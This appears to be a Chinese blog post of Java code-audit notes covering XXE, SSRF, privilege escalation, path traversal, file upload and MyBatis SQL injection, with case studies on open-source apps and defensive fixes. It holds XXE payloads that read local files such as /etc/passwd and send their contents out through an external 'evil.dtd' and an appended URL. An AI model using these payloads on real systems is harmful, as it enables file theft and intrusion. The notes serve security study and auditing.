---
title: "java代码审计"
date: 2026-12-09 23:30:00 +08:00
tags:
 - Java
 - 代码审计
 - XXE
 - SSRF
categories:
 - 代码审计
---

# java代码审计

## XXE

攻击者通常通过在XML文档的文档类型定义（DTD）中插入恶意构造的外部实体引用来利用XXE漏洞。当应用程序的XML解析器处理这个恶意XML时，它会尝试去解析并加载这些外部实体。如果外部实体指向了攻击者控制的URL，或者指向了应用程序服务器本地文件系统上的敏感文件，那么攻击者就能达到他们的目的。

### 名词定义

DTD：文档类型定义

1.内部DTD文档
<!DOCTYPE 根元素[定义内容]>

2.外部DTD文档
<!DOCTYPE 根元素 SYSTEM "DTD文件路径">

3.内外部DTD文档结合
<!DOCTYPE 根元素 SYSTEM "DTD文件路径" [定义内容]>

内部实体：

<!ENTITY 实体名称 "实体的值">

例如：
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe "hello">
]>
<foo>&xxe;</foo>

外部实体：

有SYSTEM和PUBLIC两个关键字，表示实体来自本地计算机还是公共计算机，
外部实体的引用可以利用如下协议
file:///path/to/file.ext
http://url/file.ext
php://filter/read=convert.base64-encode/resource=conf.php

例如:
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY % xxe SYSTEM "http://xxx.xxx.xxx/evil.dtd" >
%xxe;
]>
<foo>&evil;</foo>

参数实体（Parameter Entity）：通过变量名称前加%声明但只能在DTD中使用

<!ENTITY % file SYSTEM "file:///c://test/1.txt">
它们只能在 DTD 里使用

如：

<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE data [
<!ENTITY % file SYSTEM "file:///c://test/1.txt">
<!ENTITY % dtd SYSTEM "http://localhost:88/evil.xml">
%dtd; %all;
]>
<value>&send;</value>

### 漏洞危害

文件读取

拒绝服务攻击

SSRF

特定条件下的命令执行

### 有回显

对

案例：解析xml并输出指定标签的内容

![image](/img/java-audit/image-20261209-2330-001.png)

代码：

![image](/img/java-audit/image-20261209-2330-002.png)

### 无回显

XML 规范 + 解析器实现限制：不允许在内部 DTD 中用参数实体生成新的实体声明并嵌套展开

如：

```
<?xml version="1.0"?>
<!DOCTYPE root [
 <!ENTITY % file SYSTEM "file:///C:/Windows/win.ini">

 <!ENTITY % payload "
 <!ENTITY send SYSTEM 'file:///nonexistent/%file;'>
 ">

 %payload;
]>
<root>&send;</root>
```

1️⃣ %file; 读取 /etc/passwd
2️⃣ %payload; 生成：<!ENTITY send SYSTEM 'file:///nonexistent/%file;'>

3️⃣ 解析 &send; 触发错误，因为参数实体不能在标记声明中再次展开，因此必须写成

```
<?xml version="1.0"?>
<!DOCTYPE root [
 <!ENTITY % file SYSTEM "file:///etc/passwd">
 <!ENTITY % ext SYSTEM "http://127.0.0.1/evil.dtd">
 %ext;
]>
<root>&send;</root>

evil.dtd：
<!ENTITY % payload "
 <!ENTITY send SYSTEM 'file:///nonexistent/%file;'>
">
%payload;
```

1️⃣ 解析内部 DTD
2️⃣ 下载 evil.dtd
3️⃣ 在“外部 DTD 解析阶段”展开 %file;
4️⃣ 生成 send 实体

案例：定义好1.txt和2.txt，目标读取2.txt中的内容。

![image](/img/java-audit/image-20261209-2330-003.png)

![image](/img/java-audit/image-20261209-2330-004.png)

payload，首先定义两个变量实体，file为读取操作，ext为加载http://127.0.0.1/1.txt中的内容，并插入到当前结构中，先调用了%ext

```
<?xml version="1.0"?>
<!DOCTYPE root [
 <!ENTITY % file SYSTEM "file:///E:/2.txt">
 <!ENTITY % ext SYSTEM "http://127.0.0.1/1.txt">
 %ext;
]>
<root>&send;</root>
```

加载后，该xml变成如下所示，接着调用%all执行<!ENTITY % all "<!ENTITY send SYSTEM 'http://localhost:80/%file;'>">这一行

```
<?xml version="1.0"?>
<!DOCTYPE root [
 <!ENTITY % file SYSTEM "file:///E:/2.txt">
 <!ENTITY % all "<!ENTITY send SYSTEM 'http://localhost:80/%file;'>">
%all;
]>
<root>&send;</root>
```

接着如下所示，执行send操作，执行时会先执行%file变量的外部实体，接着将执行后的结果带着去访问http://localhost:80/，最终实现数据外带

```
<?xml version="1.0"?>
<!DOCTYPE root [
 <!ENTITY % file SYSTEM "file:///E:/2.txt">
 <!ENTITY send SYSTEM 'http://localhost:80/%file;'>
]>
<root>&send;</root>
```

如下

![image](/img/java-audit/image-20261209-2330-005.png)

### 审计方法

#### 黑盒

识别xml的输入点

检查 Content-Type 头是否为 application/xml 、

文件上传功能，尝试上传xml文件

数据导入/导出功能

配置文件上传

用户自定义报告/模板

SSO（单点登录）机制

各种中间件/框架的特定接口

#### 白盒

寻找关键字

原生

```
javax.xml.parsers.DocumentBuilderFactory 关键词：DocumentBuilderFactory.newInstance();
javax.xml.parsers.SAXParserFactory 关键词：SAXParserFactory.newInstance();
javax.xml.transform.TransformerFactory 关键词：TransformerFactory.newInstance();
javax.xml.validation.SchemaFactory 关键词：SchemaFactory.newInstance(
javax.xml.bind.JAXBContext 关键词：JAXBContext.newInstance(
javax.xml.stream.XMLStreamReader 关键词：XMLInputFactory.newInstance()
```

第三方

```
Dom4j 关键词：new SAXReader();
JDOM 关键词：new SAXBuilder();
Apache Commons Digester 关键词：new Digester();
XStream 关键词：new XStream(
```

### 修复

禁用dtd、禁用外部实体

## SSRF

通常是因为应用程序从用户提供的 URL 地址中获取数据，但**没有对用户输入的 URL进行充分的验证和过滤。

案例：

未对用户输入的url进行过滤，然后就直接进行http访问了。

![image](/img/java-audit/image-20261209-2330-006.png)

![image](/img/java-audit/image-20261209-2330-007.png)

![image](/img/java-audit/image-20261209-2330-008.png)

### 常见API

##### 1. Java 内置库（极高风险，无需额外依赖）

java.net.URLConnection / HttpURLConnection：最常见的利用点 。URLConnection 支持多种协议（http, https, file, ftp, jar, gopher, dict 等），极大增加了攻击面 。
java.net.URL：虽然本身不直接发起请求，但是创建连接的基础 。其中的 file:// 协议常被利用来读取服务器本地文件 。
java.net.Socket：最底层的网络 API，允许通过 IP 和端口建立原生 TCP 连接 。常用于精确的内网端口扫描和指纹识别 。
javax.imageio.ImageIO：用于图像处理，其 read(URL url) 方法底层调用 URL.openConnection()，因此继承了所有协议支持（如 file:// 读取任意文件） 。
##### 2. 第三方 HTTP 客户端库（高风险，需 Maven 依赖）

Apache HttpClient / HttpAsyncClient：功能强大的客户端，通常仅支持 http/https 。
+2

OkHttp：Square 公司开发的现代客户端，风险在于未经验证的内网地址访问 。
RestTemplate：Spring 提供的同步客户端 。虽然通常不支持 file://，但内网 HTTP 访问风险依然存在 。
其他工具：包括 Hutool (HttpUtil) 、Jsoup（支持 file:// 加载 HTML） 。
+2

### 审计与挖掘思路

##### 1. 白盒代码审计

步骤一：查依赖。优先在 pom.xml 中搜索第三方库（如 httpclient、okhttp、hutool、jsoup、RestTemplate 等） 。

步骤二：搜关键词。针对发现的库，全局搜索其发起请求的关键方法 ：

原生 API：openConnection()、openStream()、Socket(、ImageIO.read( 。

扩展库 API：execute(、HttpUtil.request()、Jsoup.connect(、getForObject( 。
##### 黑盒测试常见点

攻击者通常在以下功能点尝试 SSRF：

文件处理：URL 导入/下载文件、头像设置、在线预览 Office/PDF 。

数据获取：网页抓取（URL 预览/截图）、RSS 订阅、数据采集 。
网络/云服务：死链检测、端口扫描、Webhook 配置、OAuth 回调处理 。

审计时搜索这些关键字

```
def check_ssrf(file_content):
 """检测SSRF相关技术"""
 print("\n==== SSRF技术检测 ====")
 ssrf_techs = {
 "httpclient": ("Apache HttpClient", "execute("),
 "httpasyncclient": ("Apache HttpAsyncClient", "openConnection()"),
 "okhttp": ("OkHttp", ".execute()"),
 "hutool-all": ("Hutool", "HttpUtil.request()"),
 "jsoup": ("Jsoup", "Jsoup.connect("),
 "RestTemplate": ("Spring RestTemplate", "getForObject("),
 "WebClient": ("Spring WebClient", "get().uri(")
 }
```

npm config set prefix "E:\nodejs\node_global"

案例

这里采用的是Jsoup.connect这个外部库

![image](/img/java-audit/image-20261209-2330-009.png)

因此直接全局搜索该方法

![image](/img/java-audit/image-20261209-2330-010.png)

对传入的url未作校验并直接访问

![image](/img/java-audit/image-20261209-2330-011.png)

![image](/img/java-audit/image-20261209-2330-012.png)

![image](/img/java-audit/image-20261209-2330-013.png)

## 越权

在登入系统后，如果能够访问到不属于当前用户的接口且有具体内容的返回值，则算作越权

### 垂直越权&水平越权

从普通用户权限获取到管理员用户的权限（垂直越权）

具体测试有以下几种

普通用户可以访问管理员用户的后端接口（增删改查等）

普通用户可获取管理员用户的信息

例如：

/api/user{id} 接口未作权限校验，登入后的任何人都可以通过遍历id值来进行水平或垂直越权。

![image](/img/java-audit/image-20261209-2330-014.png)

![image](/img/java-audit/image-20261209-2330-015.png)

修复：

该接口主要用户用户查询，造成越权原因在于服务端未校验用户要查询的参数id是否是其他人的id并且没有校验他的权限是否有管理员权限

![image](/img/java-audit/image-20261209-2330-016.png)

再查询就查不到了

![image](/img/java-audit/image-20261209-2330-017.png)

#### 黑盒测试方法

用普通用户权限访问管理员用户的接口

尝试在普通用户请求中插入 "role":"ADMIN" 或 "isAdmin":true 。

#### 白盒审计

主要分析鉴权的方式

重点去查看一些功能接口，可以配合黑盒进行

##### Spring security

检查@PreAuthorize注解

![image](/img/java-audit/image-20261209-2330-018.png)

检查WebSecurityConfigurerAdapter配置：

![image](/img/java-audit/image-20261209-2330-019.png)

##### Shiro

检查配置器

![image](/img/java-audit/image-20261209-2330-020.png)

##### 修复

###### 权限控制的注解

spring security和shiro项目下经常使用注解的方式来鉴权

有以下几种

@RequiresRoles（等同于roles["admin,user"]）

作用：要求当前用户必须拥有 **指定的角色 **才能访问该方法或类。

![image](/img/java-audit/image-20261209-2330-021.png)

@RequiresPermissions（等同于perms["user:delete"]）

作用：要求当前用户必须拥有指定的权限字符串才能访问。

![image](/img/java-audit/image-20261209-2330-022.png)

@RequiresAuthentication（等同于authc）

![image](/img/java-audit/image-20261209-2330-023.png)

不检查角色或权限，仅检查是否登录。

@RequiresUser（等同于user）

![image](/img/java-audit/image-20261209-2330-024.png)

![image](/img/java-audit/image-20261209-2330-025.png)

###### 自定义filter

![image](/img/java-audit/image-20261209-2330-026.png)

###### 自定义注解

![image](/img/java-audit/image-20261209-2330-027.png)

![image](/img/java-audit/image-20261209-2330-028.png)

本质来讲，在session，token中保存一个id或username来识别当前用户身份，每次调用需要鉴权的接口是查询一下

该值是否为用户输入的id/username，是否为管理员标识即可完成很多鉴权。

## 模板注入

利用模板来生成动态的前端页面。模板引擎会提供一套生成html代码的程序，然后只需要获取用户的数据，然后放到渲染函数里，然后生成模板+用户数据的前端html页面，然后反馈给浏览器，呈现在用户面前。

java中主要产生模板注入的有FreeMarker、Thymeleaf、Velocity，产生漏洞的原因与代码注入比较类似，模板引擎在渲染模板时候如果未进行过滤，会将恶意的模板语句执行，进而造成恶意代码执行。

## 文件类其他操作

在对文件类操作时，如上传、解压缩、读取、下载、删除等，等如果没有对文件进行上传的名称或路径进行检查，则可能存在任意文件上传、服务器任意位置文件上传、任意文件读取等

### 原理

以解压缩为例上传压缩包后，如果对文件进行解压不到位，则会造成目录穿越或任意文件上传等漏洞。

Java中较为常见的场景是上传压缩包进行解压的时候，后端使用解压类直接将压缩包当中的节点解压出来，可能会通过节点的名字../跳转到上级目录中，从而导致任意目录的文件替换。如果结合系统特性和某些定时任务脚本，就可能导致RCE的执行，因此该漏洞也被标记为高危漏洞。

一个不安全代码，这里获取到压缩包中的文件名后直接进行了拼接、作为要解压缩到的目的路径。

![image](/img/java-audit/image-20261209-2330-029.png)

这里创建一个zip文件，写入一个跨目录的压缩文件。

![image](/img/java-audit/image-20261209-2330-030.png)

上传以后，发现脚本文件在E盘根目录下，实现路径穿越

![image](/img/java-audit/image-20261209-2330-031.png)

![image](/img/java-audit/image-20261209-2330-032.png)

![image](/img/java-audit/image-20261209-2330-033.png)

### 危害

配合该漏洞，可以实现一些路径的任意文件上传，造成文件覆盖，恶意脚本上传等漏洞

黑盒测试场景：

1、文件管理系统/模块，在文件管理系统或者是网站文件管理模块中基本都允许上传压缩包，并且有一

定概率允许执行解压，这个就是看源码了

2、网站的更新功能，部分源码支持在线安装更新包

3、网站插件安装，部分网站需要额外拓展功能的情况下，厂商可能会推出插件安装功能，供用户增加功

能

### 防御

在解压缩时候，对获取到的文件实例进行文件名检查，可检查是否存在.或恶意脚本jsp、jspx等后缀。

![image](/img/java-audit/image-20261209-2330-034.png)

![image](/img/java-audit/image-20261209-2330-035.png)

### 演示

#### DocSystem

上传的文件会保存在

E:/uploadTest/1/data/rdata/

##### 路径穿越+任意文件上传

/uploadDoc.do路由下实现文件上传，存在同样的问题

![image](/img/java-audit/image-20261209-2330-036.png)

期间做了很多判断，有文件大小、是否未分片传输等，但对path和name未作校验

最后在updateRealDoc方法下实现上传

![image](/img/java-audit/image-20261209-2330-037.png)

![image](/img/java-audit/image-20261209-2330-038.png)

![image](/img/java-audit/image-20261209-2330-039.png)

##### 任意文件读取

预览功能点可以查看文件

![image](/img/java-audit/image-20261209-2330-040.png)

![image](/img/java-audit/image-20261209-2330-041.png)

修改path和name即可实现路径穿越

![image](/img/java-audit/image-20261209-2330-042.png)

跟进该路由。

这里主要要确定两点

对于path是否有做过滤处理。

对于name是否有做检查校验

![image](/img/java-audit/image-20261209-2330-043.png)

这里把传入的path和name均赋给类doc的对应属性，并且又把该属性取出来赋给path和name ？？？

![image](/img/java-audit/image-20261209-2330-044.png)

在赋值阶段未对两个变量做任何检查

到这里就可以看后续是否会对path重新赋值或将path修改后赋给一个新的变量

![image](/img/java-audit/image-20261209-2330-045.png)

后续没有对path和name做任何修改，直接进入读取方法

![image](/img/java-audit/image-20261209-2330-046.png)

![image](/img/java-audit/image-20261209-2330-047.png)

直接对path和name进行拼接得到文件完整路径并读取

![image](/img/java-audit/image-20261209-2330-048.png)

##### Springboot酒店管理系统

这里对filename没有做任何过滤，直接拼接，因此可以用../../../实现跨目录

![image](/img/java-audit/image-20261209-2330-049.png)

![image](/img/java-audit/image-20261209-2330-050.png)

### 总结

该漏洞成因多因为未对传入的文件名或要保存的文件路径进行处理，最终在确定要写入的绝对路径时采取了直接拼接的方式，进而造成了

文件跨目录写入或任意类型文件上传，因此只要对跨目录操作进行过滤，可以防护大部分的危险。

![image](/img/java-audit/image-20261209-2330-051.png)

## 文件上传

### 服务端如何识别文件上传请求

通过控制http请求中的Content-Type来告诉服务器此次请求的需要按键值对方式解析参数（如id=1）还是多段数据结构（文件上传）

下面示例

```
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----abc

------abc
Content-Disposition: form-data; name="id"

1
------abc
Content-Disposition: form-data; name="file"; filename="test.txt"
Content-Type: text/plain

hello world
------abc--
```

第一段，name="id"并且id值为1，这是普通参数。

第二段，这里出现了 filename=这就是“文件分段”的标志，只要该分段存在，Servlet 容器就会把它当成“文件分段”。

### 审计思路

在对文件上传功能进行代码审计时我们主要分析整个上传流程对所上传文件做了什么样的操作。进而分
析是否能够造成任意文件上传漏洞。
我们比较关注的几点：

①、SpringBoot对JSP的限制。

②、文件后缀名是否存在白名单。

③、文件类型是否存在白名单。

④、所保存的路径是否能够解析JSP。

⑤、文件头检测。

#### 2.1 SpringBoot对JSP的限制

官方不建议 SpringBoot 使用 JSP， 并且对其做了限制，如果需要使用JSP 那么需要引入相关依赖，自建WEB-INF,web.xml等操作，这样一通操作下来失去了SpringBoot的一些特性

对其实施代码审计 直接观察pom.xml文件 查看对其写的组件

#### 2.2 文件校验类型

##### 2.2.1文件后缀名校验

这里我们主要关注后端是否对上传的文件后缀名进行了检查判断。如果在后端对后缀名没有限制。那么就极有可能存在任意文件上传漏洞

如果是前端进行了后缀名检测 ，我们只需要在BP中替换掉文件即可或者在前端中去掉限制相关的代码， 使其限制失效。

##### 2.2.2 文件后缀名校验黑名单

黑名单验证虽然对防护有一定的作用， 如果黑名单存在遗漏，那么还是可以通过fuzz 进行绕过, 建议使用白名单验证，这样只有符合白名单里的后缀名才可以进行上传。

```
// 获取文件后缀名
String Suffix = fileName.substring(fileName.lastIndexOf("."));
//黑or白名单判断
String[] SuffixList = {".jpg", ".png", ".jpeg", ".gif"}
```

##### mime type校验

校验文件类型还有一种方式检测MIME Type。也就是我们在请求中常见的 Content-Type 字段。
如果项目中使用MIME type黑白名单检测文件类型，可以分析黑白名单中是否有遗漏的敏感文件类型。

常见的MIME类型

```
https://developer.mozilla.org/en-US/search?q=MIME%20types
```

不安全写法：

```
// 仅浏览器提供，可被伪造（如Burp改包）
String mime = file.getContentType(); // Spring MultipartFile
// 可能返回 "image/png"（即使实际是PHP脚本
```

安全写法：使用Java的URLConnection 或第三方库（如Apache Tika）：

```
import java.net.URLConnection;
import org.apache.tika.Tika;

// 方法2.1：URLConnection（内置JDK）
//通过文件头来检测上传的文件内容
InputStream is = file.getInputStream();
String mime = URLConnection.guessContentTypeFromStream(is); // 如 "image/jpeg"

// 方法2.2：Apache Tika（更精准，支持多种格式）
Tika tika = new Tika();
String mime = tika.detect(file.getInputStream()); // 如 "image/png"
```

##### 2.2.3文件名操作 （重点）

这里我们所关注的就是上传保存的文件名是否会被重命名

常见的场景是后端直接接收上传的文件名，但较为安全的做法是重新随机生成文件名 比如使用UUID

```
String originalFileName = file.getOriginalFilename();
String extension = originalFileName.substring(originalFileName.lastIndexOf('.'));
String fileName = UUID.randomUUID() + extension;
```

##### 2.2.4 保存路径 （重点）

关注是否保存在本地，保存文件路径是否是在非解析路径，保存路径是否可控。

```
String filename = request.getParameter("filename"); // 用户可控
File file = new File("/uploads/" + filename); // 目录遍历风险
file.transferTo(new File("/var/www/uploads/" + filename)); // 覆盖风险
```

#### 2.2.5 是否保存在本地

现在很多项目可以说是都在向云服务器迁移，并且对数据，文件做了隔离。不同的的场景应用不同的存储服务器。
后端在对上传文件保存时无非要么是保存在服务器本地，要么保存在相关云存储服务器。比如：七牛云
OSS，阿里OSS等等。如果保存在了OSS上，尽管上传了敏感Webshell脚本，也是无法执行的。

如果需要保存到本地 需要对文件夹进行保护 （防目录穿越）

```
import java.nio.file.Path;
import java.nio.file.Paths;

Path basePath = Paths.get("/opt/uploads").toAbsolutePath().normalize();
Path resolvedPath = basePath.resolve(filename).normalize();

// 检查是否在基目录内
if (!resolvedPath.startsWith(basePath)) {
 throw new SecurityException("Path traversal detected!");
}
```

#### 2.2.6 是否解析路径

是将保存的文件保存在了 webapp/jsp 目录下，该目录可以解析 JSP 文件，进而造成了任意文件上传漏洞。
在实际项目中，所保存文件的地址可能是一个不可执行不可解析权限非常低的目录，尽管我们将WebShell上传到了目标服务器，那么也因无法解析执行而无功而返。

##### 2.2.7文件上传功能的关键字

在面对一个完整的项目中有我常用以下方式定位上传功能，比如： 查看需求文档 ， 查看Controller层 ，
部署后通过前端定位功能点 ， 全局搜索关键字 等等

```
File
FileUpload
FileUploadBase
FileItemIteratorImpl
FileItemStreamImpl
FileUtils
UploadHandleServlet
FileLoadServlet
FileOutputStream
DiskFileItemFactory
MultipartRequestEntity
MultipartFile
com.oreilly.servlet.MultipartRequest
```

### e-commerce-management-system-master

#### 任意文件上传

引入了jsp文件解析

![image](/img/java-audit/image-20261209-2330-052.png)

spring的jsp文件必须在web-inf目录下才能执行，里面的资源不能被直接访问，只有通过控制器才能访问到

全局搜索upload关键字，定位到上传接口

![image](/img/java-audit/image-20261209-2330-053.png)

代码非常简单，获取文件原始名称后，然后拼接一个随机生成的uuid和文件原始后缀直接保存。未进行文件后缀过滤，因此存在任意文件上传。

根据路由找到功能点直接上传

![image](/img/java-audit/image-20261209-2330-054.png)

![image](/img/java-audit/image-20261209-2330-055.png)

![image](/img/java-audit/image-20261209-2330-056.png)

上传jsp

![image](/img/java-audit/image-20261209-2330-057.png)

![image](/img/java-audit/image-20261209-2330-058.png)

通过这种方式上传无法进行路径穿越，因此只有这一个漏洞

![image](/img/java-audit/image-20261209-2330-059.png)

#### SQL注入

![image](/img/java-audit/image-20261209-2330-060.png)

跟进select

![image](/img/java-audit/image-20261209-2330-061.png)

![image](/img/java-audit/image-20261209-2330-062.png)

找又orderby传入的几个调用出

![image](/img/java-audit/image-20261209-2330-063.png)

跟进其中一个赋值orderby的，西安判断orderby是否为空，然后将其赋给类orderUtil，该类的构造方法会将其orderby属性设置为传入的值

![image](/img/java-audit/image-20261209-2330-064.png)

![image](/img/java-audit/image-20261209-2330-065.png)

sqlmap梭哈

![image](/img/java-audit/image-20261209-2330-066.png)

## sql注入

## JDBC注入

### jdbc

java原生自带的sql操作方式

```
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;

public class DbUtil {

 public static final String URL = "jdbc:mysql://localhost:3306/imooc";
 public static final String USER = "liulx";
 public static final String PASSWORD = "123456";

 public static void main(String[] args) throws Exception {
 //1.加载驱动程序
 Class.forName("com.mysql.jdbc.Driver");
 //2. 获得数据库连接
 Connection conn = DriverManager.getConnection(URL, USER, PASSWORD);
 //3.操作数据库，实现增删改查
 Statement stmt = conn.createStatement();
 ResultSet rs = stmt.executeQuery("SELECT user_name, age FROM imooc_goddess");
 //如果有数据，rs.next()返回true
 while(rs.next()){
 System.out.println(rs.getString("user_name")+" 年龄："+rs.getInt("age"));
 }
 }
}
```

#### 无注入情况

##### 预编译

使用预编译写法

```
Class.forName(JDBC_DRIVER); // 加载驱动
Connection connection = DriverManager.getConnection(URL, USERNAME, PASSWORD); // 获取连接
PreparedStatement preparedStatement = connection.prepareStatement(sql); // 获取sqlStatement
preparedStatement.setString(1, foo); // 设置参数
ResultSet resultSet = preparedStatement.executeQuery(); // 执行SQL
```

直接拼接的案例

![image](/img/java-audit/image-20261209-2330-067.png)

![image](/img/java-audit/image-20261209-2330-068.png)

更换预编译写法后

预编译主要写法：先用占位符在sql执行语句中进行占位，然后创建预编译对象，用预编译对象将传入的参数按位传入sql语句中。

![image](/img/java-audit/image-20261209-2330-069.png)

![image](/img/java-audit/image-20261209-2330-070.png)

##### 类型转换

这里getStudentById方法会对传入的studentid直接带入数据库查询，但是在接受时候，对参数studentId进行了int类型转换

因此这里不存在漏洞。

![image](/img/java-audit/image-20261209-2330-071.png)

![image](/img/java-audit/image-20261209-2330-072.png)

##### 字符串过滤

定义一个字符数组，对关键字进行过滤。

这个时候就要考虑，以下过滤对哪些接口进行了放行，或者构造进行绕过。

![image](/img/java-audit/image-20261209-2330-073.png)

### 定位sql执行点

一般sql查询操作会重复多次使用，那么找到查询的方法，然后全局搜，查看每一次调用时sql的拼接情况

根据变量命名特征如：sql，以及拼接方法，append、concat等全局搜索。

```
java中的字符串拼接方法：
+
append()
concat()
join()
format()
add(
```

### 案例

#### wangmarket

案例：

文件DAO中大多存放sql执行相关语句，下面就根据该语句进行全局搜索，查看在哪里进行了调用

![image](/img/java-audit/image-20261209-2330-074.png)

跟进过程中，发现部分可控参数存在filter过滤

![image](/img/java-audit/image-20261209-2330-075.png)

![image](/img/java-audit/image-20261209-2330-076.png)

![image](/img/java-audit/image-20261209-2330-077.png)

通过全局搜索，找到findMapBySqlQuery函数在tableView${url.suffix}处未进行参数过滤就直接进行查询

![image](/img/java-audit/image-20261209-2330-078.png)

## Mybatis注入

通过查看pom配置，判断是否使用mybatis组件

![image](/img/java-audit/image-20261209-2330-079.png)

同时也可以全局搜索${（mybatis未使用预编译的场景）进行查找，查看在xml后缀的文件中是否存在。

![image](/img/java-audit/image-20261209-2330-080.png)

mybatis审计思路：

首先定位到带有sql语句的xml文件或注解（较少遇到），然后通过查询语句的id值找到对应的java对象的方法。

再根据方法找到实现以及controller层的调用，最后进行数据包构造，大体如下所示：

从xml->interface->impl(实现)->Controller->抓包构造

### 案例

#### MCMS

全局搜索有三处未预编译的查询语句

![image](/img/java-audit/image-20261209-2330-081.png)

##### 第一处注入点-order

发现一处动态拼接orderby的参数

![image](/img/java-audit/image-20261209-2330-082.png)

在dao层找到具体实现

![image](/img/java-audit/image-20261209-2330-083.png)

右键跟入，找到重写的具体方法

该函数主要传入contentBean这个类，然后通过取值该类中的一些属性完成查询。

![image](/img/java-audit/image-20261209-2330-084.png)

该类以及父类中部

![image](/img/java-audit/image-20261209-2330-085.png)

![image](/img/java-audit/image-20261209-2330-086.png)

![image](/img/java-audit/image-20261209-2330-087.png)

下一步找具体调用，共四处调用，其中需要重点关注有order传参的函数调用

![image](/img/java-audit/image-20261209-2330-088.png)

第一处：

没有order参数传递

![image](/img/java-audit/image-20261209-2330-089.png)

第二处：

传入三个参数同样没有order相关的

![image](/img/java-audit/image-20261209-2330-090.png)

第三处：

同样没有

![image](/img/java-audit/image-20261209-2330-091.png)

第四处：

存在order参数传入，但是进行了过滤，参数值只能未asc或desc。

![image](/img/java-audit/image-20261209-2330-092.png)

##### 第二处注入点-tablename

根据xml配置找到具体定义函数，其中tablename为可控和点

![image](/img/java-audit/image-20261209-2330-093.png)

函数具体实现

![image](/img/java-audit/image-20261209-2330-094.png)

src/main/java/net/mingsoft/cms/action/web/MCmsAction.java中调用了一次

其中tablename在这里传递，但已经写死不可控。

![image](/img/java-audit/image-20261209-2330-095.png)

![image](/img/java-audit/image-20261209-2330-096.png)

##### 第三处注入点-itemkey

![image](/img/java-audit/image-20261209-2330-097.png)

依旧没有什么可以跟进的

##### jar包

部分源代码不会直接下载，需要maven 下载

下载好后，在jar包中找到新的sql配置文件

![image](/img/java-audit/image-20261209-2330-098.png)

###### 第一处-queryBySQL

<select id="queryBySQL" resultType="Map" databaseId="mysql">

此处table、key、orderby、begin、end参数均为直接拼接，如果输入可控则可以直接注入。

在这个包（namespace）的地方找到该函数具体定义

![image](/img/java-audit/image-20261209-2330-099.png)

函数定义

![image](/img/java-audit/image-20261209-2330-100.png)

查找具体实现，发现有多个函数，这里先跟含有orderby参数，且begin和end为null的位置（存在orderby的大概率有注入）

![image](/img/java-audit/image-20261209-2330-101.png)

跟进发现，该函数会接收一个modelId和一个Map，

![image](/img/java-audit/image-20261209-2330-102.png)

再看queryBySql函数调用时候的参数

其中tablename为写死，我们无法控制，所以重点应该放在orderby，判断该参数是否可控

![image](/img/java-audit/image-20261209-2330-103.png)

tablename参数不可控。

![image](/img/java-audit/image-20261209-2330-104.png)

回看函数queryDiyFormData，其中orderby的赋值主要依赖形参params进行传递，将params中键名为orderBy的键值付给orderby。

![image](/img/java-audit/image-20261209-2330-105.png)

同时对orderby进行了空格过滤，如果存在sql注入的话需要用内联注入进行替换空格。

![image](/img/java-audit/image-20261209-2330-106.png)

mysql中注释可以替代空格的作用

![image](/img/java-audit/image-20261209-2330-107.png)

所以下一步就是寻找如何传入这个参数。

这里有两处调用了该函数

![image](/img/java-audit/image-20261209-2330-108.png)

先看第一处

![image](/img/java-audit/image-20261209-2330-109.png)

这里规定了一个必须的参数modelId，然后剩下的参数均用hashmap进行保存

![image](/img/java-audit/image-20261209-2330-110.png)

其中函数BasicUtil.assemblyRequestMap用来实现保存传入的其他参数，并将结果存储在一个map中。

```
Map<String, Object> map = BasicUtil.assemblyRequestMap();
```

assemblyRequestMap方法如下：

![image](/img/java-audit/image-20261209-2330-111.png)

因此只需要传入modelId和orderBy就可以实现最小sql注入调用。

![image](/img/java-audit/image-20261209-2330-112.png)

同理第二个接口也是一样

![image](/img/java-audit/image-20261209-2330-113.png)

回到最初的mapper层实现

在queryBySQL查询语句中，参数key是可控参数的话，也可以实现注入。

![image](/img/java-audit/image-20261209-2330-114.png)

跟进找到这个重构的queryBySQL函数（这里queryBySQL函数有重构，因此只能一个一个看过去，不过大部分都没有具体调用）

![image](/img/java-audit/image-20261209-2330-115.png)

继续跟上层，这里tablename也是上层传递，同时where是一个hashmap，里面以键值对的形式存放了两个形参fieldName和fieldValue，这两个值也是从上层进行传递。

![image](/img/java-audit/image-20261209-2330-116.png)

继续跟进，查看在哪里有调用这个方法，有两处，其中方法一传递的where值是在类中，且在上层不可控，因此无法使用

![image](/img/java-audit/image-20261209-2330-117.png)

![image](/img/java-audit/image-20261209-2330-118.png)

方法二这里实现了wheres的传递，这里if判断的两个条件都可以进行注入，其中注入点在fieldName这里。

![image](/img/java-audit/image-20261209-2330-119.png)

回看之前的xml，发现对key值未进行预编译而item进行了预编译，因此只有参数fieldName可以实现sql注入。

![image](/img/java-audit/image-20261209-2330-120.png)

像如下图另一个queryBySql方法的参数传递就无法实现sql注入，因为在该查询语句中键名可以注入而键值不行，即使id可控也无法完成注入

![image](/img/java-audit/image-20261209-2330-121.png)

最小验证poc

![image](/img/java-audit/image-20261209-2330-122.png)

![image](/img/java-audit/image-20261209-2330-123.png)

###### 第二处-updateBySQL

xml中配置如下，${table}、${name}、${key}、${item}都存在直接拼接，如果可控的话均可以进行注入。

![image](/img/java-audit/image-20261209-2330-124.png)

跟进方法和实现

![image](/img/java-audit/image-20261209-2330-125.png)

![image](/img/java-audit/image-20261209-2330-126.png)

tablename依旧写死，这里重点看fields参数的key键名与where参数的键名与键值是否可控。

![image](/img/java-audit/image-20261209-2330-127.png)

其中filed参数获取逻辑如下

首先通过assemblyRequestMap将所有参数保存在requestMap中

然后判断输入的参数是否在内置好的参数白名单中，通过fieldMap.containsKey(s)进行对比

后续还进行了其他的拼接，但由于键值不可控因此不存在sql注入

在白名单判断这里，因为只有指定类型的参数输入才可以进行拼接，所以大概率也不存在sql注入。

![image](/img/java-audit/image-20261209-2330-128.png)

白名单获取如下，这里通过注解定位到mdiy_model这张表

![image](/img/java-audit/image-20261209-2330-129.png)

然后将该表中modelfield中的值取出来，构建成一个白名单list

大概如下所示：然后用判断参数中是否有name或age，如果有就保存在field中

```
{
 "name" : "user_name",
 "age" : "user_age"
}
```

![image](/img/java-audit/image-20261209-2330-130.png)

最后where这里，只保存了modelId这个参数，但是对该参数进行了sql注入检查，且数据类型为int型，所以不存在注入。

![image](/img/java-audit/image-20261209-2330-131.png)

###### 第三处-query

